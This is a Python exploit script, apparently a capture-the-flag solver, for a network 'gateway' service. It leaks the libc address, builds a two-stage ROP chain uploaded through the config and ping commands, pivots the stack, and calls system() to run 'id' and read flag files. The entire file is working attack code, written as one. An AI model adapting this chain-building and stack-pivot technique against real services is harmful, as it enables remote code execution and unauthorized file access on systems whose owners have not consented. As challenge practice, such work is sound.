import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_two_stage():
    host, port = get_target()
    print(f"[*] Connecting to {host}:{port}...")
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    pop_rsi = libc_base + 0x2be51
    pop_rdx_rbx = libc_base + 0x904a9
    pop_rbp = 0x40129b    # binary
    leave_ret = 0x401382  # binary
    ret = 0x401240        # binary
    read_plt = 0x401100   # binary

    blob_addr = 0x4040a0
    stage2_addr = 0x404800

    print(f"[+] libc_base:   {hex(libc_base)}")
    print(f"[+] system:      {hex(system_addr)}")
    print(f"[+] stage2_addr: {hex(stage2_addr)}")

    # Stage 1 inside operator_blob:
    # fake_rbp1 at blob_addr + 0x10
    fake_rbp1 = blob_addr + 0x10
    rop1 = [
        0,                      # dummy rbp
        pop_rdi, 0,             # fd = 0
        pop_rsi, stage2_addr,   # buf = stage2_addr
        pop_rdx_rbx, 0x200, 0,  # count = 0x200
        read_plt,               # read(0, stage2_addr, 0x200)
        pop_rbp, stage2_addr,   # rbp = stage2_addr
        leave_ret               # pivot to stage2_addr!
    ]
    rop1_bytes = b"".join(p64(x) for x in rop1)
    blob_data = bytearray(512)
    blob_data[0x10:0x10+len(rop1_bytes)] = rop1_bytes

    # Upload stage 1
    print("[*] Uploading Stage 1 into operator_blob...")
    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    # Trigger ping
    print("[*] Triggering ping...")
    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp1) + p64(leave_ret) + p64(0)
    assert len(trailer) == 24
    s.sendall(trailer)

    recv_until(s, b'pipeline flushed.\n')
    print("[+] Stage 1 pivoted! Now sending Stage 2 payload...")

    # Stage 2 payload:
    # At stage2_addr:
    # [stage2_addr]: dummy rbp (popped by leave)
    # [stage2_addr + 8]: ret (alignment)
    # [stage2_addr + 16]: pop_rdi
    # [stage2_addr + 24]: cmd_addr (stage2_addr + 0x100)
    # [stage2_addr + 32]: system_addr
    cmd = b"id; cat flag* /flag* flag.txt 2>&1\x00"
    cmd_addr = stage2_addr + 0x100

    rop2 = [
        0,              # dummy rbp
        ret,            # alignment
        pop_rdi,
        cmd_addr,
        system_addr,
        libc_base + 0x455f0, # exit(0)
    ]
    rop2_bytes = b"".join(p64(x) for x in rop2)

    stage2_payload = bytearray(0x200)
    stage2_payload[0:len(rop2_bytes)] = rop2_bytes
    stage2_payload[0x100:0x100+len(cmd)] = cmd

    time.sleep(0.1)
    s.sendall(bytes(stage2_payload))

    print("[*] Stage 2 sent! Reading results...")
    out = b""
    start = time.time()
    while time.time() - start < 3.0:
        try:
            s.settimeout(1.0)
            chunk = s.recv(4096)
            if not chunk: break
            out += chunk
            print(f"[!] RECEIVED: {chunk.decode('latin1', errors='replace')}")
        except socket.timeout:
            break
        except Exception as e:
            print(f"[-] Recv exc: {e}")
            break

    print(f"[+] Total received: {out}")
    s.close()

if __name__ == '__main__':
    test_two_stage()
